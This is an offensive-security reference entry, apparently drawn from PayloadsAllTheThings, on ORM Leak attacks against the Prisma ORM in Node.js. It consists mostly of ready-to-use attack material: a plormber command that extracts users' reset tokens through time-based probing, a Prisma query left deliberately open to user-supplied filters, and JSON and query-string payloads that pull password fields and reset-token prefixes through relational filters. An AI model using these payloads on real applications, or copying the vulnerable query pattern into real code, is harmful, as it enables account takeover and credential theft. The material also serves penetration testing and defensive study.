---
id: patt-orm-leak-prisma-node.js
name: ORM Leak — Prisma (Node.JS)
description: **Tools**:
tags: [web, payloadsallthethings, orm, orm-leak, sqlalchemy]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:ORM Leak/README.md
---

## Prisma (Node.JS)

**Tools**:

* [elttam/plormber](https://github.com/elttam/plormber) - tool for exploiting ORM Leak time-based vulnerabilities

    ```ps1
    plormber prisma-contains \
        --chars '0123456789abcdef' \
        --base-query-json '{"query": {PAYLOAD}}' \
        --leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \
        --contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \
        --verbose-stats \
        https://some.vuln.app/articles/time-based;
    ```

**Example**:

Example of an ORM leak in Node.JS with Prisma.

```js
const posts = await prisma.article.findMany({
  where: req.query.filter as any // Vulnerable to ORM Leaks
})
```

Use the include to return all the fields of user records that have created an article

```json
{
  "filter": {
    "include": {
      "createdBy": true
    }
  }
}
```

Select only one field

```json
{
  "filter": {
    "select": {
      "createdBy": {
        "select": {
          "password": true
        }
      }
    }
  }
}
```

### Relational Filtering

#### One-to-One

* [`filter[createdBy][resetToken][startsWith]=06`](http://127.0.0.1:9900/articles?filter[createdBy][resetToken][startsWith]=)

#### Many-to-Many

```json
{
  "query": {
    "createdBy": {
      "departments": {
        "some": {
          "employees": {
            "some": {
              "departments": {
                "some": {
                  "employees": {
                    "some": {
                      "departments": {
                        "some": {
                          "employees": {
                            "some": {
                              "{fieldToLeak}": {
                                "startsWith": "{testStartsWith}"
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```
